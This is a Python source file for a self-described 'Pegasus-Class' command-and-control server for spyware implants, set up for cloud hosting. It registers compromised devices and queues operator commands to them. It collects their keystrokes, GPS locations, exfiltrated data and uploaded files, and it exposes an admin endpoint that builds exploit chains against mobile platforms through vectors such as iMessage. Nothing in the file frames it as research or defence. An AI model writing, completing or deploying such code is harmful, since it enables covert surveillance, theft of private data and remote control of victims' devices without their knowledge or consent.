#!/usr/bin/env python3
"""
c2_server.py — Pegasus-Class C2 Server v2.0
Render-optimized: single port for HTTP + WebSocket, $PORT env var support
"""

import os
import sys
import json
import time
import asyncio
import hashlib
import logging
import argparse
import ssl
import tempfile
from pathlib import Path
from datetime import datetime, timezone
from typing import Optional, Dict, Any

import aiohttp
from aiohttp import web, WSMsgType
import aiohttp_cors

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from core.secure_channel import SecureChannel
from core.device_manager import DeviceManager
from core.exploit_chain import ExploitChain, TargetPlatform

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(name)s: %(message)s',
    handlers=[
        logging.StreamHandler(),
    ]
)
log = logging.getLogger('C2Server')

class PegasusC2Server:
    """
    Main C2 server — single port mode for Render compatibility.
    HTTP + WebSocket served on the same port (no dual-server architecture).
    """
    
    def __init__(self, port: int = 10000, host: str = "0.0.0.0",
                 db_path: str = "data/pegasus.db", use_ssl: bool = False):
        self.port = port
        self.host = host
        self.db_path = db_path
        self.use_ssl = use_ssl
        
        # Core components
        self.secure_channel = SecureChannel()
        self.device_manager = DeviceManager(db_path)
        
        # WebSocket connections
        self.ws_connections: Dict[str, web.WebSocketResponse] = {}
        self.admin_connections: Dict[str, web.WebSocketResponse] = {}
        
        # Active exploit chains
        self.exploit_chains: Dict[str, dict] = {}
        
        # Command queues per device
        self.command_queues: Dict[str, asyncio.Queue] = {}
        
        # Setup directories
        Path("data").mkdir(exist_ok=True)
        Path("data/payloads").mkdir(exist_ok=True)
        Path("data/exfiltrated").mkdir(exist_ok=True)
        Path("data/exploits").mkdir(exist_ok=True)
        
        log.info(f"[+] Pegasus C2 Server v2.0 initialized")
        log.info(f"[+] Database: {db_path}")
    
    def _generate_self_signed_certs(self) -> tuple:
        """Generate self-signed certs for local SSL testing."""
        cert_dir = Path("certs")
        cert_dir.mkdir(exist_ok=True)
        cert_file = cert_dir / "cert.pem"
        key_file = cert_dir / "key.pem"
        
        if not cert_file.exists() or not key_file.exists():
            from cryptography import x509
            from cryptography.x509.oid import NameOID
            from cryptography.hazmat.primitives import hashes
            from cryptography.hazmat.primitives.asymmetric import rsa
            from cryptography.hazmat.backends import default_backend
            import datetime
            
            key = rsa.generate_private_key(
                public_exponent=65537,
                key_size=2048,
                backend=default_backend()
            )
            
            subject = issuer = x509.Name([
                x509.NameAttribute(NameOID.COUNTRY_NAME, "US"),
                x509.NameAttribute(NameOID.STATE_OR_PROVINCE_NAME, "California"),
                x509.NameAttribute(NameOID.LOCALITY_NAME, "San Francisco"),
                x509.NameAttribute(NameOID.ORGANIZATION_NAME, "Pegasus C2"),
                x509.NameAttribute(NameOID.COMMON_NAME, "pegasus-c2.local"),
            ])
            
            cert = x509.CertificateBuilder().subject_name(
                subject
            ).issuer_name(
                issuer
            ).public_key(
                key.public_key()
            ).serial_number(
                x509.random_serial_number()
            ).not_valid_before(
                datetime.datetime.now(datetime.timezone.utc)
            ).not_valid_after(
                datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=365)
            ).sign(key, hashes.SHA256(), default_backend())
            
            with open(key_file, "wb") as f:
                f.write(key.private_bytes(
                    encoding=serialization.Encoding.PEM,
                    format=serialization.PrivateFormat.TraditionalOpenSSL,
                    encryption_algorithm=serialization.NoEncryption()
                ))
            
            with open(cert_file, "wb") as f:
                f.write(cert.public_bytes(serialization.Encoding.PEM))
            
            log.info("[+] Generated self-signed certificates")
        
        return str(cert_file), str(key_file)
    
    # --- Implant WebSocket Handler ---
    async def handle_implant_ws(self, request: web.Request) -> web.WebSocketResponse:
        ws = web.WebSocketResponse(max_msg_size=10485760)
        await ws.prepare(request)
        
        device_id = None
        try:
            # Wait for X3DH handshake
            handshake_msg = await ws.receive_json()
            
            if handshake_msg.get("type") == "handshake":
                device_id = handshake_msg.get("device_id", f"implant_{int(time.time())}")
                
                # Process identity key exchange
                identity_key = handshake_msg.get("identity_key", "")
                signed_prekey = handshake_msg.get("signed_prekey", "")
                
                # Initialize secure channel for this device
                session_id = hashlib.sha256(f"{device_id}:{time.time()}:{os.urandom(16).hex()}".encode()).hexdigest()[:16]
                
                self.ws_connections[device_id] = ws
                self.command_queues[device_id] = asyncio.Queue()
                
                # Register device
                self.device_manager.register_device(device_id, {
                    "device_id": device_id,
                    "platform": handshake_msg.get("platform", "unknown"),
                    "ip": request.remote or "unknown",
                    "identity_key": identity_key,
                    "signed_prekey": signed_prekey,
                    "session_id": session_id,
                    "first_seen": datetime.now(timezone.utc).isoformat(),
                    "last_seen": datetime.now(timezone.utc).isoformat(),
                    "status": "online",
                    "commands_sent": 0,
                    "data_exfiltrated": "0 B"
                })
                
                await ws.send_json({
                    "type": "handshake_ack",
                    "session_id": session_id,
                    "server_identity_key": self.secure_channel.get_identity_key(),
                    "ephemeral_key": self.secure_channel.get_ephemeral_key(),
                    "heartbeat_interval": 30
                })
                
                log.info(f"[+] Implant connected: {device_id} ({handshake_msg.get('platform', 'unknown')})")
                await self._broadcast_admin({"type": "device_connected", "device_id": device_id})
            
            # Main message loop
            async for msg in ws:
                if msg.type == WSMsgType.TEXT:
                    data = json.loads(msg.data)
                    msg_type = data.get("type", "")
                    
                    if msg_type == "heartbeat":
                        self.device_manager.update_device(device_id, {"last_seen": datetime.now(timezone.utc).isoformat()})
                        
                        # Check for queued commands
                        if device_id and device_id in self.command_queues:
                            cmd_queue = self.command_queues[device_id]
                            if not cmd_queue.empty():
                                try:
                                    cmd = cmd_queue.get_nowait()
                                    await ws.send_json(cmd)
                                except asyncio.QueueEmpty:
                                    pass
                        
                        await ws.send_json({"type": "heartbeat_ack"})
                    
                    elif msg_type == "command_result":
                        cmd_id = data.get("command_id", "unknown")
                        status = data.get("status", "unknown")
                        result = data.get("result", "")
                        log.info(f"[*] Command {cmd_id} from {device_id}: {status}")
                        self.device_manager.store_command_result(device_id, cmd_id, status, result)
                        await self._broadcast_admin({
                            "type": "command_result",
                            "device_id": device_id,
                            "command_id": cmd_id,
                            "status": status
                        })
                    
                    elif msg_type == "exfiltrated_data":
                        data_type = data.get("data_type", "unknown")
                        content = data.get("content", "")
                        self.device_manager.store_exfiltrated_data(device_id, data_type, content)
                        await self._broadcast_admin({
                            "type": "exfiltrated",
                            "device_id": device_id,
                            "data_type": data_type,
                            "preview": content[:100] if isinstance(content, str) else str(content)[:100]
                        })
                    
                    elif msg_type == "keylog":
                        keys = data.get("keys", "")
                        self.device_manager.store_exfiltrated_data(device_id, "keylog", keys)
                    
                    elif msg_type == "location":
                        lat = data.get("lat", 0)
                        lon = data.get("lon", 0)
                        self.device_manager.store_exfiltrated_data(device_id, "location", f"{lat},{lon}")
                        self.device_manager.update_device_location(device_id, lat, lon)
                        await self._broadcast_admin({
                            "type": "location_update",
                            "device_id": device_id,
                            "lat": lat,
                            "lon": lon
                        })
                    
                    elif msg_type == "terminal_data":
                        # Forward terminal output to admin
                        await self._broadcast_admin({
                            "type": "terminal_data",
                            "device_id": device_id,
                            "data": data.get("data", "")
                        })
                
                elif msg.type == WSMsgType.ERROR:
                    log.error(f"[-] WS error from {device_id}: {ws.exception()}")
                    break
        
        except Exception as e:
            log.error(f"[-] Implant handler error: {e}")
        finally:
            if device_id:
                self.ws_connections.pop(device_id, None)
                self.command_queues.pop(device_id, None)
                if device_id in self.device_manager.devices:
                    self.device_manager.update_device(device_id, {"status": "offline"})
                log.info(f"[-] Implant disconnected: {device_id}")
                await self._broadcast_admin({"type": "device_disconnected", "device_id": device_id})
        
        return ws
    
    # --- Admin Dashboard WebSocket ---
    async def handle_admin_ws(self, request: web.Request) -> web.WebSocketResponse:
        ws = web.WebSocketResponse()
        await ws.prepare(request)
        
        admin_id = f"admin_{int(time.time())}_{os.urandom(4).hex()}"
        self.admin_connections[admin_id] = ws
        
        # Send initial state
        await ws.send_json({
            "type": "init",
            "stats": self.device_manager.get_stats(),
            "devices": self.device_manager.get_all_devices()
        })
        
        try:
            async for msg in ws:
                if msg.type == WSMsgType.TEXT:
                    data = json.loads(msg.data)
                    cmd_type = data.get("type", "")
                    
                    if cmd_type == "send_command":
                        target_id = data.get("device_id")
                        command = data.get("command", {})
                        
                        if target_id in self.command_queues:
                            await self.command_queues[target_id].put(command)
                            self.device_manager.increment_command_count(target_id)
                            await ws.send_json({
                                "type": "command_queued",
                                "device_id": target_id,
                                "command": command
                            })
                        else:
                            await ws.send_json({
                                "type": "error",
                                "message": f"Device {target_id} not connected"
                            })
                    
                    elif cmd_type == "build_exploit_chain":
                        platform = data.get("platform", "android")
                        vector = data.get("vector", "imessage")
                        
                        chain = ExploitChain()
                        exploit_id = chain.build_chain(TargetPlatform[platform.upper()], vector)
                        
                        self.exploit_chains[exploit_id] = {
                            "id": exploit_id,
                            "platform": platform,
                            "vector": vector,
                            "status": "built",
                            "created": datetime.now(timezone.utc).isoformat()
                        }
                        
                        await ws.send_json({
                            "type": "exploit_chain_ready",
                            "exploit_id": exploit_id,
                            "platform": platform,
                            "vector": vector
                        })
        
        except Exception as e:
            log.error(f"[-] Admin WS error: {e}")
        finally:
            self.admin_connections.pop(admin_id, None)
        
        return ws
    
    # --- Terminal WebSocket ---
    async def handle_terminal_ws(self, request: web.Request) -> web.WebSocketResponse:
        ws = web.WebSocketResponse()
        await ws.prepare(request)
        
        async def terminal_forward(msg_data):
            if not ws.closed:
                try:
                    await ws.send_json(msg_data)
                except:
                    pass
        
        try:
            async for msg in ws:
                if msg.type == WSMsgType.TEXT:
                    data = json.loads(msg.data)
                    if data.get("type") == "command":
                        input_text = data.get("input", "")
                        # Handle terminal commands
                        args = input_text.strip().split()
                        if not args:
                            continue
                        
                        cmd = args[0].lower()
                        response = ""
                        
                        if cmd == "devices":
                            devices = self.device_manager.get_all_devices()
                            response = f"\nConnected devices ({len(devices)}):\n"
                            for d in devices:
                                response += f"  [{d.get('status', '?')}] {d.get('device_id', '?')} - {d.get('platform', '?')}\n"
                        
                        elif cmd == "stats":
                            stats = self.device_manager.get_stats()
                            response = f"\nC2 Statistics:\n"
                            response += f"  Online:  {stats.get('online', 0)}\n"
                            response += f"  Offline: {stats.get('offline', 0)}\n"
                            response += f"  Files:   {stats.get('files', 0)}\n"
                            response += f"  Data:    {stats.get('data_size', '0 B')}\n"
                        
                        elif cmd == "help":
                            response = """
Available commands:
  devices         - List all connected implants
  stats           - Show C2 statistics
  select <id>     - Select a device for commands
  send <cmd>      - Send command to selected device
  help            - Show this help
  clear           - Clear the terminal
  exit            - Close connection
"""
                        
                        elif cmd == "clear":
                            await ws.send_json({"type": "terminal_data", "data": "\033[2J\033[H"})
                            continue
                        
                        elif cmd == "exit":
                            await ws.close()
                            break
                        
                        else:
                            response = f"\nUnknown command: {cmd}\nType 'help' for available commands.\n"
                        
                        await ws.send_json({"type": "output", "data": response})
        
        except Exception as e:
            log.error(f"[-] Terminal WS error: {e}")
        
        return ws
    
    # --- HTTP Handlers ---
    async def handle_http_index(self, request: web.Request) -> web.FileResponse:
        return web.FileResponse(Path("web/dashboard.html"))
    
    async def handle_http_terminal(self, request: web.Request) -> web.FileResponse:
        return web.FileResponse(Path("web/terminal.html"))
    
    async def handle_api_stats(self, request: web.Request) -> web.Response:
        return web.json_response(self.device_manager.get_stats())
    
    async def handle_api_devices(self, request: web.Request) -> web.Response:
        return web.json_response(self.device_manager.get_all_devices())
    
    async def handle_api_device(self, request: web.Request) -> web.Response:
        device_id = request.match_info.get("device_id")
        device = self.device_manager.get_device(device_id)
        if device:
            return web.json_response(device)
        return web.json_response({"error": "Device not found"}, status=404)
    
    async def handle_prekey_bundle(self, request: web.Request) -> web.Response:
        return web.json_response(self.secure_channel.get_pre_key_bundle())
    
    async def handle_upload(self, request: web.Request) -> web.Response:
        reader = await request.multipart()
        field = await reader.next()
        
        if field and field.name == "file":
            filename = field.filename or f"upload_{int(time.time())}"
            device_id = request.query.get("device_id", "unknown")
            
            save_path = Path("data/exfiltrated") / f"{device_id}_{int(time.time())}_{filename}"
            size = 0
            
            with open(save_path, "wb") as f:
                while True:
                    chunk = await field.read_chunk(65536)
                    if not chunk:
                        break
                    f.write(chunk)
                    size += len(chunk)
            
            self.device_manager.store_exfiltrated_data(
                device_id, "file", f"FILE: {filename} ({size} bytes)", str(save_path)
            )
            
            return web.json_response({"status": "ok", "size": size, "path": str(save_path)})
        
        return web.json_response({"error": "No file"}, status=400)
    
    async def handle_healthz(self, request: web.Request) -> web.Response:
        """Health check endpoint for Render."""
        return web.json_response({"status": "ok", "implants": len(self.ws_connections)})
    
    async def _broadcast_admin(self, message: dict):
        disconnected = []
        for admin_id, ws in self.admin_connections.items():
            try:
                await ws.send_json(message)
            except:
                disconnected.append(admin_id)
        for admin_id in disconnected:
            self.admin_connections.pop(admin_id, None)
    
    async def periodic_stats_broadcast(self):
        while True:
            await asyncio.sleep(5)
            try:
                stats = self.device_manager.get_stats()
                await self._broadcast_admin({"type": "stats", "stats": stats})
            except:
                pass
    
    def setup_routes(self, app: web.Application):
        # HTTP pages
        app.router.add_get("/", self.handle_http_index)
        app.router.add_get("/dashboard", self.handle_http_index)
        app.router.add_get("/terminal", self.handle_http_terminal)
        
        # WebSocket endpoints (same port as HTTP — Render single port)
        app.router.add_get("/ws", self.handle_implant_ws)
        app.router.add_get("/admin", self.handle_admin_ws)
        app.router.add_get("/terminal_ws", self.handle_terminal_ws)
        
        # REST API
        app.router.add_get("/api/stats", self.handle_api_stats)
        app.router.add_get("/api/devices", self.handle_api_devices)
        app.router.add_get("/api/devices/{device_id}", self.handle_api_device)
        app.router.add_get("/api/prekey_bundle", self.handle_prekey_bundle)
        app.router.add_post("/api/upload", self.handle_upload)
        
        # Health check for Render
        app.router.add_get("/healthz", self.handle_healthz)
        
        # Static files
        app.router.add_static("/web", path="web", show_index=False)
        
        # CORS
        cors = aiohttp_cors.setup(app, defaults={
            "*": aiohttp_cors.ResourceOptions(
                allow_credentials=True,
                expose_headers="*",
                allow_headers="*"
            )
        })
        for route in list(app.router.routes()):
            try:
                cors.add(route)
            except:
                pass
    
    async def run(self):
        """Start the C2 server on a single port."""
        ssl_ctx = None
        
        if self.use_ssl:
            cert_file, key_file = self._generate_self_signed_certs()
            ssl_ctx = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
            ssl_ctx.load_cert_chain(cert_file, key_file)
            ssl_ctx.check_hostname = False
            ssl_ctx.verify_mode = ssl.CERT_NONE
        
        # Single app for all routes (HTTP + WS on same port)
        app = web.Application(client_max_size=10485760)
        self.setup_routes(app)
        
        # Start stats broadcast
        asyncio.create_task(self.periodic_stats_broadcast())
        
        # Start single server
        runner = web.AppRunner(app)
        await runner.setup()
        
        proto = "https" if self.use_ssl else "http"
        ws_proto = "wss" if self.use_ssl else "ws"
        
        site = web.TCPSite(runner, self.host, self.port, ssl_context=ssl_ctx)
        await site.start()
        
        log.info(f"[+] C2 Server running on {proto}://{self.host}:{self.port}")
        log.info(f"[+] Dashboard:  {proto}://{self.host}:{self.port}/")
        log.info(f"[+] Implant WS: {ws_proto}://{self.host}:{self.port}/ws")
        log.info(f"[+] Admin WS:   {ws_proto}://{self.host}:{self.port}/admin")
        log.info(f"[+] Terminal:   {proto}://{self.host}:{self.port}/terminal")
        log.info("[*] Waiting for implants...")
        
        # Keep alive
        await asyncio.Event().wait()


def main():
    # Render provides PORT env var (default 10000)
    port = int(os.environ.get("PORT", "10000"))
    use_ssl = os.environ.get("USE_SSL", "false").lower() == "true"
    
    parser = argparse.ArgumentParser(description="Pegasus-Class C2 Server v2.0")
    parser.add_argument("--port", type=int, default=port, help=f"Server port (default: {port}, from $PORT env)")
    parser.add_argument("--host", type=str, default="0.0.0.0", help="Bind address")
    parser.add_argument("--db", type=str, default="data/pegasus.db", help="Database path")
    parser.add_argument("--ssl", action="store_true", default=use_ssl, help="Enable SSL/WSS")
    args = parser.parse_args()
    
    server = PegasusC2Server(
        port=args.port,
        host=args.host,
        db_path=args.db,
        use_ssl=args.ssl
    )
    
    try:
        asyncio.run(server.run())
    except KeyboardInterrupt:
        log.info("[*] Server shutting down...")
        sys.exit(0)
    except Exception as e:
        log.error(f"[-] Fatal error: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()